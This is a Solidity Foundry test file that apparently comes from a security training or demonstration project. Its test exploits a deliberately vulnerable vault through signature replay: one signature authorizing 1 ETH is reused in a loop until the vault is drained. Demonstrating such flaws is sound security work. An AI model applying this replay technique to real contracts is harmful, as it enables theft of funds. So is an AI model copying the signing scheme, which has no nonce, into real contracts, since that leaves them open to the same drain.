// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import { EtherShieldTest } from "./helpers/EtherShieldTest.sol";
import { VulnerableSigVault } from "../src/vulnerable/VulnerableSigVault.sol";
import { MessageHashUtils } from "@openzeppelin/contracts/utils/cryptography/MessageHashUtils.sol";

contract SigVaultTest is EtherShieldTest {
    uint256 internal constant FUNDS = 5 ether;

    address internal signer;
    uint256 internal signerKey;

    function setUp() public override {
        super.setUp();
        (signer, signerKey) = makeAddrAndKey("signer");
    }

    function test_Exploit_SameSignatureDrainsVault() public {
        VulnerableSigVault vault = new VulnerableSigVault{ value: FUNDS }(signer);
        // The signer authorizes ONE payment of 1 ETH.
        bytes memory signature = _signLegacy(alice, 1 ether);

        vm.startPrank(alice);
        for (uint256 i; i < 5; i++) {
            vault.claim(1 ether, signature);
        }
        vm.stopPrank();

        assertEq(alice.balance, INITIAL_BALANCE + FUNDS);
        assertEq(address(vault).balance, 0);
    }

    function _signLegacy(address recipient, uint256 amount) internal view returns (bytes memory) {
        bytes32 digest =
            MessageHashUtils.toEthSignedMessageHash(keccak256(abi.encode(recipient, amount)));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(signerKey, digest);
        return abi.encodePacked(r, s, v);
    }
}
